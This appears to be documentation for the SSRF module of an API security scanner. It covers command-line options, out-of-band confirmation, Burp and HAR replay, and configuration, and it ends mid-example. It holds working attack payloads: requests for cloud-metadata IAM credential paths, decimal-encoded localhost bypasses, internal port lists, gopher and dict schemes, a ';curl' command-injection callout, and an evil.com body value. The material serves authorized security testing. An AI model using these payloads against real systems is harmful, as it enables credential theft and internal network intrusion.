# SSRF Testing (API7)

The SSRF Testing Module detects **OWASP API7 - Server-Side Request Forgery** vulnerabilities: cases where an API can be tricked into making outbound requests to internal infrastructure, cloud metadata endpoints, or external systems controlled by an attacker.

The module runs in isolation as `apileaks owasp ssrf --target URL` (the recommended focused red-team invocation) or as part of an orchestrated `scan` run, where it is included by default or selected with `--modules ssrf`. This page documents the module itself and every SSRF-specific command-line option, each with a title, a description, and an example.

> **Note:** `full` and `main` are deprecated, hidden aliases of `scan` (still functional, but they emit a stderr notice). `full --modules ssrf` is now `apileaks owasp ssrf`.

## 📋 Table of Contents

- [Overview](#overview)
- [Quick Start](#quick-start)
- [Command Reference](#command-reference)
  - [Enable the module (`--modules ssrf`)](#enable-the-module---modules-ssrf)
  - [Safe Mode (`--safe-mode`)](#safe-mode---safe-mode)
  - [OOB callback URL (`--ssrf-callback-url`)](#oob-callback-url---ssrf-callback-url)
  - [Automatic OAST confirmation (`--oast`)](#automatic-oast-confirmation-oast)
  - [Additional internal targets (`--ssrf-internal-targets`)](#additional-internal-targets---ssrf-internal-targets)
  - [Additional URL schemes (`--ssrf-schemes`)](#additional-url-schemes---ssrf-schemes)
  - [Port scanning (`--ssrf-scan-ports`)](#port-scanning---ssrf-scan-ports)
  - [JSON body injection (`--ssrf-body-injection`)](#json-body-injection---ssrf-body-injection)
  - [Forced body injection methods (`--ssrf-body-methods`)](#forced-body-injection-methods---ssrf-body-methods)
  - [Aggressive mode (`--allow-aggressive-ssrf`)](#aggressive-mode---allow-aggressive-ssrf)
  - [Spec-seeded scan (`--openapi` / `--postman`)](#spec-seeded-scan---openapi----postman)
  - [Burp Suite XML import (`--burp-xml`)](#burp-suite-xml-import---burp-xml)
  - [HAR file import (`--har`)](#har-file-import---har)
  - [Explicit body field (`--ssrf-body-field`)](#explicit-body-field---ssrf-body-field)
- [Import Sources & Full Replay Mode](#import-sources--full-replay-mode)
- [Configuration (YAML)](#configuration-yaml)
- [Detection Techniques](#detection-techniques)
- [Injection Points](#injection-points)
- [Attack Scenarios](#-attack-scenarios)
- [Finding Categories](#finding-categories)
- [Safe Mode Interaction Matrix](#safe-mode-interaction-matrix)
- [Remediation](#remediation)

## 🎯 Overview

SSRF vulnerabilities occur when an API accepts a user-supplied URL and fetches it server-side without validating that the destination is an authorized external host. Attackers exploit this to reach internal services, cloud instance-metadata endpoints (which expose IAM credentials), and arbitrary internal ports — all from outside the network perimeter.

Key behaviors of the module:

- **Read-only by default.** In the absence of `--ssrf-body-injection` and `--allow-aggressive-ssrf`, the module restricts itself to query-parameter and header injection on any endpoint method. No JSON body probes, no port scans, no redirect-chain probes are issued.
- **Safe Mode compatible.** When `--safe-mode` is active the module skips all POST/PUT/PATCH/DELETE endpoints entirely and suppresses body injection and port-scan probes, ensuring no state-changing request is ever issued.
- **Cloud metadata coverage.** Five cloud providers are probed with provider-specific headers (GCP `Metadata-Flavor: Google`, Azure `Metadata: true`) to maximize detection fidelity on hosted infrastructure.
- **Deduplication.** At most one finding per `(endpoint, category, logical_target)` tuple is emitted per scan run. Subsequent duplicate payloads are merged into the existing finding's `payload` field.

## 🚀 Quick Start

```bash
# Minimal scan — query param + header injection only (no body probes)
python apileaks.py owasp ssrf --target https://api.example.com

# Body injection on all endpoints — the most common real-world attack vector.
# Use --ssrf-body-methods to force POST probes regardless of what discovery saw.
python apileaks.py owasp ssrf \
  --target https://api.example.com \
  --ssrf-body-methods POST,PUT,PATCH

# Full red-team scan: body injection + blind OOB + bypass encodings + port scan
python apileaks.py owasp ssrf \
  --target https://api.example.com \
  --ssrf-body-methods POST,PUT,PATCH \
  --ssrf-callback-url https://xyz.interact.sh \
  --allow-aggressive-ssrf \
  --ssrf-scan-ports 22,80,443,8080,8443,3306,5432,6379,27017

# Feed real observed traffic from a Burp Suite XML export (Full Replay Mode)
python apileaks.py owasp ssrf \
  --target https://api.example.com \
  --burp-xml ~/burp_proxy_history.xml

# Feed a HAR file captured in Chrome DevTools or Caido (Full Replay Mode)
python apileaks.py owasp ssrf \
  --target https://api.example.com \
  --har ~/traffic.har

# Combine both import sources and force-probe an extra field
python apileaks.py owasp ssrf \
  --target https://api.example.com \
  --burp-xml ~/burp.xml \
  --ssrf-body-field avatarUrl \
  --ssrf-callback-url https://xyz.interact.sh

# SSRF alongside other modules in an orchestrated scan
python apileaks.py scan \
  --target https://api.example.com \
  --modules ssrf,auth,bola
```

### Two-Phase SSRF Workflow

The recommended approach when you don't have a spec: use `par` to find URL-accepting parameters first, then target them with `owasp ssrf`.

```bash
# Phase 1 — discover which endpoints accept URL parameters
python apileaks.py par \
  --target https://api.example.com/v1/proxy \
  --methods GET
# Look for MEDIUM findings tagged OWASP API7 — those are SSRF candidates.

# Phase 2 — exploit confirmed URL params with SSRF probes
python apileaks.py owasp ssrf \
  --target https://api.example.com \
  --ssrf-internal-targets 169.254.169.254 \
  --ssrf-body-methods POST,PUT,PATCH
```

When you already have a spec (OpenAPI or Postman), skip Phase 1 and feed it directly to `owasp ssrf` with `--openapi`:

```bash
curl -s https://api.example.com/openapi.json -o /tmp/spec.json

python apileaks.py owasp ssrf \
  --target https://api.example.com \
  --openapi /tmp/spec.json \
  --ssrf-body-methods POST,PUT,PATCH \
  --ssrf-internal-targets 169.254.169.254
```

## 📖 Command Reference

All SSRF options are supplied to `apileaks owasp ssrf` (single-module) or to `scan` when running SSRF alongside other modules. The following options control SSRF behavior directly.

**Options at a glance:**

| Option | What it controls |
|--------|------------------|
| `--modules ssrf` | Enable the SSRF module |
| `--safe-mode` | Restrict to non-state-changing methods; skip body/port/redirect probes |
| `--ssrf-callback-url URL` | OOB listener URL for blind SSRF detection (heuristic) |
| `--oast` | Automatic out-of-band **confirmation** via an Interactsh collaborator (emits `SSRF_BLIND_CONFIRMED`) |
| `--oast-server HOST` | Interactsh collaborator host for `--oast` (default `oast.pro`); use for self-hosted servers |
| `--oast-token TOKEN` | Authorization token for an authenticated self-hosted Interactsh collaborator |
| `--oast-xxe` | Extend `--oast` to out-of-band XXE (emits `XXE_OOB_CONFIRMED`) |
| `--oast-cmdi` | Extend `--oast` to out-of-band OS command injection (emits `CMDI_OOB_CONFIRMED`) |
| `--oast-ssti` | Extend `--oast` to out-of-band SSTI/RCE (emits `SSTI_OOB_CONFIRMED`) |
| `--ssrf-internal-targets HOST` | Add extra internal hosts/IPs to probe (repeatable) |
| `--ssrf-schemes SCHEME` | Add extra URL schemes to test (repeatable) |
| `--ssrf-scan-ports PORTS` | Comma-separated ports for internal port scanning |
| `--ssrf-body-injection` | Inject payloads into JSON request body fields on POST/PUT/PATCH |
| `--ssrf-body-methods METHODS` | Force body injection with specific HTTP methods (e.g. `POST,PUT`) regardless of what the discovery engine recorded for the endpoint |
| `--allow-aggressive-ssrf` | Enable port scanning and redirect-chain probes |
| `--burp-xml PATH` | Feed a Burp Suite Proxy History XML export into the module (Full_Replay_Mode) |
| `--har PATH` | Feed a HAR file (Burp, Caido, Chrome DevTools, Firefox) into the module (Full_Replay_Mode) |
| `--ssrf-body-field FIELD` | Explicitly name a JSON body field to always probe (repeatable, additive) |
| `--openapi PATH` | OpenAPI/Swagger spec that seeds the module with known endpoints (repeatable). When supplied, discovery wordlist is skipped and parameter fuzzing is disabled — only SSRF probes run against the spec-declared endpoints |
| `--postman PATH` | Postman collection as an endpoint seed source (repeatable, merged with `--openapi`) |

### Enable the module (`--modules ssrf`)

**Description.** Selects the SSRF module. Run it in isolation with `apileaks owasp ssrf`, or include it in an orchestrated `scan` via `--modules`. With no SSRF-specific flags, the module runs in its safe, read-only default mode: query-parameter and header injection only, no body probes, no port scans.

**Example:**

```bash
# SSRF only (isolated single-module run)
python apileaks.py owasp ssrf --target https://api.example.com

# SSRF alongside BOLA and Auth (orchestrated scan)
python apileaks.py scan --target https://api.example.com --modules ssrf,bola,auth
```

### Safe Mode (`--safe-mode`)

**Description.** Enables Safe Mode globally. With Safe Mode on the SSRF module:
- Skips all endpoints whose HTTP method is POST, PUT, PATCH, or DELETE.
- Skips all JSON body injection probes even when `--ssrf-body-injection` is set.
- Skips all port-scanning probes even when `--allow-aggressive-ssrf` and `--ssrf-scan-ports` are set.
- Skips all redirect-chain probes.
- Still issues query-parameter and header injection probes on GET/HEAD endpoints.

**Example:**

```bash
python apileaks.py owasp ssrf \
  --target https://api.example.com \
  --safe-mode
```

### OOB callback URL (`--ssrf-callback-url`)

**Description.** Supplies an operator-controlled out-of-band (OOB) listener URL for blind SSRF detection. The module injects this URL into every injection point (query params, headers, and — when body injection is enabled — JSON body fields) and emits an `SSRF_BLIND` (CRITICAL) finding when the server returns a 2xx response without reflecting any internal-target signatures, indicating it may have fetched the URL. The operator must independently verify the hit on their OOB listener (e.g. Burp Collaborator, Interactsh).

When this option is omitted, blind SSRF probes are not issued.

**Example:**

```bash
# Using Interactsh or Burp Collaborator as the OOB listener
python apileaks.py owasp ssrf \
  --target https://api.example.com \
  --ssrf-callback-url https://xyz.interact.sh
```

### Automatic OAST confirmation (`--oast`)

**Description.** `--oast` turns blind-SSRF *guessing* into blind-SSRF *confirmation*. Instead of supplying a single callback URL and reading the inline HTTP response, the module registers an [Interactsh](https://github.com/projectdiscovery/interactsh) collaborator session and mints a **unique subdomain per injection point**. After the probing sweep it polls the collaborator and, for every subdomain that received a real out-of-band interaction (DNS lookup, HTTP fetch, …), emits an `SSRF_BLIND_CONFIRMED` (CRITICAL) finding — correlated to the exact parameter, header, or body field that carried the payload. No manual listener-watching required.

`--oast` and `--ssrf-callback-url` are independent. With `--oast` you do not need a callback URL; the collaborator domain is generated for you. If the collaborator cannot be reached, registration fails **non-fatally** and the scan falls back to the inline `SSRF_BLIND` heuristic (and any `--ssrf-callback-url` you supplied).

**How it works:**

1. **register** — generate an RSA-2048 keypair and register the public key with the collaborator.
2. **mint + inject** — each query param, SSRF-prone header, and (on POST/PUT/PATCH) JSON body field gets its own `<unique>.oast.pro` subdomain injected as `http://<unique>.oast.pro`.
3. **poll + correlate** — the collaborator returns interactions encrypted with RSA-OAEP/SHA-256 (AES key) + AES-256-CTR (payloads); the client decrypts them and maps each back to the injection point via its unique subdomain.
4. **report** — one `SSRF_BLIND_CONFIRMED` per confirmed subdomain, aggregating all observed protocols (e.g. `dns, http`).

**Default & self-hosted servers.** The default public collaborators are ProjectDiscovery's `oast.pro` / `oast.site` (the legacy `interact.sh` is frequently offline and is not used). For private engagements, run your own Interactsh server and point the scan at it:

```bash
# Public collaborator (default oast.pro) — zero setup
python apileaks.py owasp ssrf \
  --target https://api.example.com \
  --oast

# Cover JSON body blind endpoints whose field name is non-standard
# (e.g. callback_url, page_url) — add them with --ssrf-body-field
python apileaks.py owasp ssrf \
  --target https://api.example.com \
  --oast \
  --ssrf-body-field callback_url --ssrf-body-field page_url

# Self-hosted Interactsh server (private infra), optionally authenticated
python apileaks.py owasp ssrf \
  --target https://api.example.com \
  --oast \
  --oast-server oast.mycorp.internal \
  --oast-token "$INTERACTSH_TOKEN"
```

**Example finding.** When the target performs an out-of-band request to the minted subdomain:

```
SSRF_BLIND_CONFIRMED (CRITICAL) — API7
Endpoint:  POST /payments/notify
Payload:   body[callback_url]=http://<unique>.oast.pro
Evidence:  Confirmed blind SSRF via body injection into 'callback_url'. The server
           initiated an out-of-band dns, http interaction to the unique collaborator
           subdomain '<unique>' (source 203.0.113.10). This proves the target
           fetched/resolved an attacker-controlled URL.
```

> **Note.** `SSRF_BLIND` (heuristic, inline 2xx guess) and `SSRF_BLIND_CONFIRMED` (real out-of-band callback) are distinct categories. The latter is proof, not inference.

#### Extending OAST to XXE and command injection

The same collaborator + per-payload correlation confirms two more blind classes. Both are opt-in on top of `--oast` (they send XML bodies / shell metacharacters, which are more intrusive than plain URL injection):

- **`--oast-xxe`** injects XML external-entity payloads (an external general entity and an external-DTD parameter entity), each carrying a unique subdomain. When the target's XML parser resolves the entity it fetches the collaborator — reported as `XXE_OOB_CONFIRMED`. Skipped under `--safe-mode`.
- **`--oast-cmdi`** injects OS command-injection payloads (`;curl http://<oast>`, `$(...)`, backticks, `nslookup`) into query params, the `User-Agent` header, and JSON body fields. A confirmed callback is reported as `CMDI_OOB_CONFIRMED`.
- **`--oast-ssti`** injects server-side template-injection payloads for the common engines (Jinja2, ERB, Freemarker, Smarty, Twig) that execute a callout on evaluation (SSTI → RCE), into query params and JSON body fields. A confirmed callback is reported as `SSTI_OOB_CONFIRMED`.

```bash
# Confirm blind SSRF, XXE, command injection and SSTI out-of-band in one pass
python apileaks.py owasp ssrf \
  --target https://api.example.com \
  --oast --oast-xxe --oast-cmdi --oast-ssti
```

Each confirmed finding names the exact injection point (vector, injection type, parameter) that produced the out-of-band interaction.

### Additional internal targets (`--ssrf-internal-targets`)

**Description.** Adds extra internal hostnames or IP addresses to the built-in probe set. The option is **repeatable** — pass it once per host. Provided hosts are merged with `additional_internal_targets` (no duplicates). These supplement the built-in set; they do not replace it.

Built-in targets include: `127.0.0.1`, `localhost`, `169.254.169.254`, `metadata.google.internal`, plus the five cloud-provider metadata paths (AWS IMDSv1, GCP, Azure, DigitalOcean, Oracle Cloud).

**Example:**

```bash
python apileaks.py owasp ssrf \
  --target https://api.example.com \
  --ssrf-internal-targets 10.0.0.1 \
  --ssrf-internal-targets 172.16.0.1 \
  --ssrf-internal-targets internal-db.corp
```

### Additional URL schemes (`--ssrf-schemes`)

**Description.** Adds extra dangerous URL schemes to test beyond the built-in list (`file://`, `ftp://`, `gopher://`, `dict://`, `sftp://`, `ldap://`). The option is **repeatable**. These are injected into query parameters and headers alongside the built-in schemes.

**Example:**

```bash
python apileaks.py owasp ssrf \
  --target https://api.example.com \
  --ssrf-schemes tftp:// \
  --ssrf-schemes redis://
```

### Port scanning (`--ssrf-scan-ports`)

**Description.** Comma-separated list of internal ports to probe via SSRF (e.g. `22,80,443,8080`). Payloads of the form `http://127.0.0.1:{PORT}/` are injected into query parameters. Port scanning requires `--allow-aggressive-ssrf` to be set; providing `--ssrf-scan-ports` without it emits a non-terminating stderr warning and has no effect.

When this option is omitted, no port-scanning probes are issued regardless of `--allow-aggressive-ssrf`.

**Example:**

```bash
python apileaks.py owasp ssrf \
  --target https://api.example.com \
  --allow-aggressive-ssrf \
  --ssrf-scan-ports 22,80,443,8080,8443,3306,5432,6379,27017
```

### JSON body injection (`--ssrf-body-injection`)

**Description.** Enables SSRF payload injection into JSON request body fields on POST, PUT, and PATCH endpoints. The module injects every internal target and scheme payload into 15 commonly vulnerable field names: `url`, `uri`, `target`, `webhook`, `callback`, `imageUrl`, `avatarUrl`, `feedUrl`, `importUrl`, `source`, `endpoint`, `api`, `service`, `host`, `destination`. Each probe uses `Content-Type: application/json`. Suppressed automatically when `--safe-mode` is active.

The module uses the HTTP method the discovery engine recorded for the endpoint. If the endpoint was only seen as `GET` during discovery (even though it also accepts POST with a URL in the body), body injection won't fire unless you also pass `--ssrf-body-methods`.

**Example:**

```bash
python apileaks.py owasp ssrf \
  --target https://api.example.com \
  --ssrf-body-injection
```

### Forced body injection methods (`--ssrf-body-methods`)

**Description.** The most important flag for real-world SSRF. Comma-separated list of HTTP methods to force for all body injection probes, overriding whatever method the discovery engine saw for the endpoint. This solves the most common real-world gap: an API accepts a URL in a JSON body on a POST endpoint (`{"image_url": "...", "webhook": "..."}`) but the discovery engine only exercised it as GET, so body injection would silently be skipped.

When `--ssrf-body-methods` is provided, `--ssrf-body-injection` is implied automatically (you don't need both flags).

```
POST /api/v1/user/profile-picture   ← discovery only saw GET
{"image_url": "http://evil.com"}    ← body injection never runs
```

With `--ssrf-body-methods POST`, the module explicitly sends POST requests to every endpoint with all 15 body field payloads, regardless of how discovery catalogued them.

**Example:**

```bash
# Force POST body injection on all endpoints (even those discovered as GET)
python apileaks.py owasp ssrf \
  --target https://api.example.com \
  --ssrf-body-methods POST

# Force all three body-carrying methods
python apileaks.py owasp ssrf \
  --target https://api.example.com \
  --ssrf-body-methods POST,PUT,PATCH

# Real-world attack scenario — profile picture / webhook endpoint
python apileaks.py owasp ssrf \
  --target https://api.example.com \
  --ssrf-body-methods POST \
  --ssrf-callback-url https://xyz.interact.sh

# Equivalent curl commands the module generates internally:
# curl -X POST https://api.example.com/v1/profile-picture \
#   -H "Content-Type: application/json" \
#   -d '{"image_url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/"}'
#
# curl -X POST https://api.example.com/v1/profile-picture \
#   -H "Content-Type: application/json" \
#   -d '{"url": "http://2130706433/"}' ← decimal bypass for 127.0.0.1
```

### Aggressive mode (`--allow-aggressive-ssrf`)

**Description.** The aggressive opt-in. Unlocks two high-impact probe types that are suppressed by default:

1. **Internal port scanning** — requires `--ssrf-scan-ports` to list target ports.
2. **Redirect-chain probes** — tests credentials-prefix (`http://target@external/`) and query-redirect (`http://external/?next=http://target/`) payloads against every internal target via query params and headers.

Both probe types are skipped when `--safe-mode` is active even if `--allow-aggressive-ssrf` is set.

**Example:**

```bash
python apileaks.py owasp ssrf \
  --target https://api.example.com \
  --allow-aggressive-ssrf \
  --ssrf-scan-ports 80,443,8080,8443,3306
```

### Spec-seeded scan (`--openapi` / `--postman`)

**Description.** Feeds a known API spec into `owasp ssrf` so it probes spec-declared endpoints directly — without running the wordlist discovery phase. When `--openapi` or `--postman` is supplied:

1. All operations from the spec are converted into scope endpoints.
2. Wordlist discovery is skipped entirely — no `/api`, `/v1`, `/admin` probes are issued.
3. Parameter fuzzing is disabled — only the SSRF module runs.
4. The module tests every spec endpoint with the full SSRF probe set (query params, headers, body injection if enabled).

This is the recommended way to run `owasp ssrf` against a known API because it scopes the scan precisely to real endpoints and is dramatically faster than wordlist discovery against paths that don't exist.

Both options are repeatable and merged when both are supplied.

**Example:**

```bash
# Download the spec once, then scan against it
curl -s https://api.example.com/openapi.json -o /tmp/spec.json

python apileaks.py owasp ssrf \
  --target https://api.example.com \
  --openapi /tmp/spec.json \
  --ssrf-body-methods POST,PUT,PATCH \
  --ssrf-internal-targets 172.16.0.1

# Combine OpenAPI + Postman sources
python apileaks.py owasp ssrf \
  --target https://api.example.com \
  --openapi /tmp/openapi.json \
  --postman /tmp/collection.json \
  --ssrf-body-methods POST
```

> **Tip**: when the target runs FastAPI, Flask, or any framework that auto-exposes `/openapi.json` or `/swagger.json`, pull the spec directly:
> ```bash
> curl -s http://localhost:8000/openapi.json -o /tmp/spec.json
> python apileaks.py owasp ssrf --target http://localhost:8000 --openapi /tmp/spec.json
> ```

### Burp Suite XML import (`--burp-xml`)

**Description.** Feeds a Burp Suite Proxy History XML export into the SSRF module. The file is parsed before any probes are issued — a missing or malformed file raises an error immediately with a descriptive message. Each `<item>` element in the XML produces one replay request. The `<request>` content is base64-decoded when the `base64="true"` attribute is present, or used as-is otherwise. Only requests with a `Content-Type: application/json` body that parses as a JSON object are eligible for body injection; non-JSON requests are skipped silently.

Requests are probed in **Full Replay Mode**: the complete original header set (including `Authorization`, `Cookie`, and any custom headers) is used as the base for every probe, and only URL-like body field values are replaced with SSRF payloads. All other body fields keep their original values. Passing `--burp-xml` automatically enables body injection — you do not need to also pass `--ssrf-body-injection`.

Malformed `<item>` elements (missing `<request>`, corrupt base64) are logged as warnings and skipped without aborting the remaining items.

**Example:**

```bash
# Replay all Burp-captured requests with SSRF probes, using original auth headers
python apileaks.py owasp ssrf \
  --target https://api.example.com \
  --burp-xml ~/burp_proxy_history.xml

# Combine with blind OOB detection
python apileaks.py owasp ssrf \
  --target https://api.example.com \
  --burp-xml ~/burp_proxy_history.xml \
  --ssrf-callback-url https://xyz.interact.sh
```

### HAR file import (`--har`)

**Description.** Feeds a HAR (HTTP Archive) JSON file into the SSRF module. HAR files can be exported from Burp Suite Logger, Caido, Hetty, Chrome DevTools, or Firefox. Each entry in `log.entries[].request` becomes one replay request. The path is extracted as path + query string only (scheme and host are stripped). A missing file or invalid JSON raises an `ImportSourceError` immediately. An absent or empty `log.entries` is silently treated as zero requests.

Like `--burp-xml`, replay uses **Full Replay Mode** and automatically enables body injection.

Malformed HAR entries are logged as warnings and skipped.

**Example:**

```bash
# Feed a HAR captured in Chrome DevTools
python apileaks.py owasp ssrf \
  --target https://api.example.com \
  --har ~/devtools_export.har

# Feed a Caido HAR export and add an explicit extra body field
python apileaks.py owasp ssrf \
  --target https://api.example.com \
  --har ~/caido_traffic.har \
  --ssrf-body-field avatarUrl

# Both import sources at once
python apileaks.py owasp ssrf \
  --target https://api.example.com \
  --burp-xml ~/burp.xml \
  --har ~/caido.har
```

### Explicit body field (`--ssrf-body-field`)

**Description.** Names an additional JSON body field that should always be probed with SSRF payloads, regardless of what auto-detection or import sources identify. The option is **repeatable** — pass it once per field. Provided field names are merged into the resolved body field set at the **highest priority**, so they are always included even if the spec, the import source, or the generic fallback list would not have included them.

`--ssrf-body-field` is **additive** — it never replaces the fields auto-detected from Burp XML / HAR sources or the generic `JSON_BODY_FIELDS` fallback. When used together with `--burp-xml` or `--har`, both the explicit fields and the import-source-detected fields are probed.

When `--ssrf-body-field` is the only import-source-related flag (no `--burp-xml` / `--har`), it adds the named fields to all endpoints without activating Full Replay Mode.

**Body field priority (highest → lowest):**

```
--ssrf-body-field values        (always included, highest priority)
  ↓
Burp XML / HAR auto-detected URL-like fields
  ↓
OpenAPI / Swagger spec fields
  ↓
JSON_BODY_FIELDS generic fallback
```

Duplicates across sources are deduplicated, with the highest-priority occurrence winning.

**Example:**

```bash
# Always probe 'internalEndpoint' and 'proxyUrl' in addition to auto-detected fields
python apileaks.py owasp ssrf \
  --target https://api.example.com \
  --ssrf-body-methods POST \
  --ssrf-body-field internalEndpoint \
  --ssrf-body-field proxyUrl

# Combine with HAR import — both sources are additive
python apileaks.py owasp ssrf \
  --target https://api.example.com \
  --har ~/traffic.har \
  --ssrf-body-field customUrlField
```

**OAST confirmation over replayed requests.** Combine import sources with `--oast`
to confirm blind SSRF out-of-band on captured traffic. Each URL-like body field of
the replayed request is injected with a unique collaborator subdomain **while the
capture's original auth/session headers are preserved**, so a DNS/HTTP callback
confirms the vulnerability in the real authenticated context — reported as
`SSRF_BLIND_CONFIRMED` (replay source), with the collaborator timestamp and
captured request in the evidence.

```bash
# Replay a captured request and confirm blind SSRF out-of-band
python apileaks.py owasp ssrf \
  --target https://api.example.com \
  --har ~/traffic.har \
  --oast
```

## 🗂️ Import Sources & Full Replay Mode

The module supports three new input sources that feed real observed traffic into body injection probes. All parsing lives in `utils/import_sources.py`.

### How Full Replay Mode works

When a request is loaded from `--burp-xml` or `--har`:

1. **Original headers are preserved** — `Authorization`, `Cookie`, and every custom header from the captured request become the base header set for each probe. The module does not strip or replace auth context; what was captured is what gets replayed.
2. **Body is replayed in full** — the complete original body is used as the base. Only fields classified as URL-like have their values replaced by SSRF payloads. All other fields keep their original values, including non-URL strings, integers, and nested objects.
3. **Probe URL = `--target` base URL + imported path** — the scheme and host from the captured URL are discarded; only the path and query string are combined with the `--target` you supply at the CLI. This means you can capture traffic against production and replay it against staging without any manual editing.
4. **Safe Mode applies** — when `--safe-mode` is active, Full Replay Mode skips state-changing methods (POST, PUT, PATCH, DELETE) imported from the file, consistent with the global safe mode behavior.

### URL-like field auto-detection

A body field is classified as URL-like — and therefore eligible for SSRF payload injection — when either of the following is true:

- Its **name** (case-insensitive) contains any of the URL_Like_Keywords: `url`, `uri`, `host`, `endpoint`, `target`, `webhook`, `callback`, `redirect`, `link`, `href`, `src`, `source`, `dest`, `destination`, `fetch`, `import`, `feed`, `avatar`, `image`, `thumbnail`, `imageUrl`, `avatarUrl`, `feedUrl`, `importUrl`.
- Its **string value** starts with `http://` or `https://` (case-insensitive), regardless of field name.

When both rules match the same field, the field is included exactly once in the probe set.

### Supported import formats

| Format | CLI flag | Exported from |
|--------|----------|---------------|
| Burp Suite XML | `--burp-xml PATH` | Burp Proxy → HTTP History → Save items (XML) |
| HAR JSON | `--har PATH` | Burp Suite Logger, Caido, Hetty, Chrome DevTools, Firefox |

### Error handling

| Condition | Behavior |
|-----------|----------|
| File does not exist | `ImportSourceError` raised immediately, before any probes |
| Burp XML is not valid XML | `ImportSourceError` raised immediately |
| HAR file is not valid JSON or missing `log` key | `ImportSourceError` raised immediately |
| Single malformed `<item>` or HAR entry | Warning logged, item skipped, rest continues |
| Non-JSON body in an imported request | `body` set to `None`; request skipped for body injection |

### Example: targeting an endpoint with auth-dependent SSRF

```bash
# 1. Capture authenticated requests in Burp Suite Proxy History.
# 2. Export: Proxy → HTTP History → select all → right-click → Save items.
# 3. Replay against staging with SSRF probes, preserving all auth headers:
python apileaks.py owasp ssrf \
  --target https://staging-api.example.com \
  --burp-xml ~/burp_history.xml \
  --ssrf-callback-url https://xyz.interact.sh

# The module will:
#  • Parse every <item> in the XML
#  • Auto-detect URL-like body fields (imageUrl, webhook, callback, etc.)
#  • Replay each request with original Authorization/Cookie headers
#  • Replace only URL-like field values with SSRF payloads
#  • Emit findings for any that returns 2xx or matches an internal-target signature
```



SSRF options can also be set under `owasp_testing.ssrf_testing`. All fields have safe defaults, so an existing configuration that omits them loads unchanged and resolves to read-only behavior.

```yaml
owasp_testing:
  enabled_modules: ["ssrf"]

  ssrf_testing:
    enabled: true

    # Built-in internal targets (always probed)
    internal_targets:
      - "127.0.0.1"
      - "localhost"
      - "169.254.169.254"
      - "metadata.google.internal"

    # Authoritative safe-mode flag (usually set globally via --safe-mode)
    safe_mode: false

    # OOB callback URL for blind SSRF detection (null = disabled)
    callback_url: null

    # Automatic OAST (out-of-band) confirmation via Interactsh
    oast_enabled: false        # --oast
    oast_server: null          # --oast-server (null = oast.pro)
    oast_token: null           # --oast-token (self-hosted auth)

    # Extra internal hosts to probe in addition to the built-ins
    additional_internal_targets: []

    # Extra URL schemes to test in addition to the built-ins
    additional_schemes: []

    # Gate for port-scan and redirect-chain probes
    allow_port_scan: false

    # Ports to probe when allow_port_scan is true
    scan_ports:
      - 22
      - 80
      - 443
      - 8080
      - 8443
      - 3306
      - 5432
      - 6379
      - 27017

    # Enable IP-encoding bypass payload generation
    bypass_encodings: true

    # Enable JSON body injection on POST/PUT/PATCH
    body_injection: false

    # Force these HTTP methods for body injection probes regardless of what
    # the discovery engine recorded for each endpoint (empty = use endpoint's method)
    body_injection_methods: []

    # Path to a Burp Suite Proxy History XML export (null = disabled)
    burp_xml_path: null

    # Path to a HAR (HTTP Archive) JSON file (null = disabled)
    har_path: null

    # Extra body field names to always probe regardless of auto-detection
    extra_body_fields: []

    # OpenAPI/Swagger spec paths — when set, wordlist discovery and parameter
    # fuzzing are skipped; only SSRF probes run against spec-declared endpoints
    # (equivalent to passing --openapi on the CLI).
    openapi_paths: []

    # Postman collection paths — merged with openapi_paths when both are set
    postman_paths: []
```

| Field | CLI equivalent | Default | Purpose |
|-------|----------------|---------|---------|
| `safe_mode` | `--safe-mode` | `false` | Restrict to safe methods; skip body/port/redirect probes |
| `callback_url` | `--ssrf-callback-url` | `null` | OOB listener URL for blind SSRF (heuristic) |
| `oast_enabled` | `--oast` | `false` | Automatic OAST confirmation via Interactsh |
| `oast_server` | `--oast-server` | `null` | Collaborator host (`null` → `oast.pro`) |
| `oast_token` | `--oast-token` | `null` | Auth token for self-hosted collaborator |
| `additional_internal_targets` | `--ssrf-internal-targets` | `[]` | Extra hosts to probe |
| `additional_schemes` | `--ssrf-schemes` | `[]` | Extra URL schemes to test |
| `allow_port_scan` | `--allow-aggressive-ssrf` | `false` | Gate for port scan + redirect-chain |
| `scan_ports` | `--ssrf-scan-ports` | 9 common ports | Ports to probe internally |
| `bypass_encodings` | — | `true` | Generate IP-encoding bypass payloads |
| `body_injection` | `--ssrf-body-injection` | `false` | Inject into JSON body fields |
| `body_injection_methods` | `--ssrf-body-methods` | `[]` | Force these HTTP methods for body probes, overriding discovery |
| `burp_xml_path` | `--burp-xml` | `null` | Path to Burp Suite XML export; activates Full Replay Mode |
| `har_path` | `--har` | `null` | Path to HAR JSON file; activates Full Replay Mode |
| `extra_body_fields` | `--ssrf-body-field` | `[]` | Additional body field names to always probe (highest priority) |
| `openapi_paths` | `--openapi` | `[]` | Spec sources — skips discovery/param-fuzzing, probes spec endpoints only |
| `postman_paths` | `--postman` | `[]` | Postman collection sources — merged with openapi_paths |

## 🔍 Detection Techniques

### 1. Query parameter injection

SSRF payloads are injected into the following query parameter names on every endpoint, regardless of HTTP method (subject to safe-mode method restrictions):

```
url, uri, target, dest, redirect, host
```

### 2. Header injection

SSRF payloads are injected into the following HTTP headers on every endpoint:

```
X-Forwarded-For, Referer, X-Forwarded-Host, X-Forwarded-Proto
```

### 3. JSON body injection (opt-in)

> **⚠️ Important — discovery gap**: The module uses the HTTP method the discovery engine recorded for each endpoint. If discovery only exercised `GET /api/v1/profile-picture`, body injection silently skips it even though the endpoint accepts `POST {"image_url": "..."}`. **Always use `--ssrf-body-methods POST` (or `POST,PUT,PATCH`) to force body probes on all endpoints regardless of what discovery saw.** This is the most common SSRF attack surface in real-world APIs and the most commonly missed.

When body injection is enabled (via `--ssrf-body-injection` or `--ssrf-body-methods`), payloads are sent as single-key JSON bodies `{"field_name": payload}` with `Content-Type: application/json` for each of the 15 field names:

```
url, uri, target, webhook, callback, imageUrl, avatarUrl,
feedUrl, importUrl, source, endpoint, api, service, host, destination
```

The module generates one probe per `(field_name × internal_target)` combination. For a target with 4 internal targets + 5 cloud metadata probes + 7 bypass encodings = 16 internal probes × 15 fields = 240 POST requests per endpoint. This covers the real-world patterns:

```http
POST /api/v1/user/profile-picture
Content-Type: application/json

{"imageUrl": "http://169.254.169.254/latest/meta-data/iam/security-credentials/"}
```

```http
POST /api/v2/tools/validate-url
Content-Type: application/json

{"endpoint": "http://2130706433/"}         ← decimal-encoded 127.0.0.1 (bypass)
```

```http
POST /api/v1/webhook
Content-Type: application/json

